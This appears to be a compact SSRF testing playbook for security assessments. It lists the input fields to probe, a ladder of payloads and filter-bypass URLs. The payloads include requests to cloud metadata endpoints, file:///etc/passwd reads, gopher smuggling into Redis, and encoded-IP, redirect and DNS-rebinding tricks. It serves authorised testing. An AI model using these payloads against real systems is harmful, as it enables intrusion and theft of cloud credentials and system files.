# SSRF playbook

## Where to look

Params/fields that take a URL or hostname: import, webhook, avatar-from-url,
preview, proxy, "fetch this CSV", email image URLs, PDF fetchers. Also the
`Host` header, DNS names in request bodies, S3-style bucket references.

## The ladder (each step is evidence)

1. `http://127.0.0.1:<port>` → a service banner in the response?
2. `http://169.254.169.254/latest/meta-data/` (cloud metadata) or
   `http://100.100.100.200/latest/meta-data/` (Alibaba) → instance data?
3. `file:///etc/passwd` → does the scheme pass through?
4. `gopher://127.0.0.1:6379/_INFO` → protocol smuggling, if reachable.

## Bypasses (in order)

decimal IP `http://2130706433/` · octal `http://0177.0.0.0.1/` ·
`http://0x7f.1/` · `http://127.1/` · `http://user@127.0.0.1/` ·
`http://[::1]/` · a redirect hop through your own VPS (302 → internal) ·
`http://127.0.0.1.nip.io/` · DNS rebinding (last resort).

## Note

SSRF to localhost-only resources is usually lower severity than SSRF to the
metadata endpoint — say which one you have in the verdict.
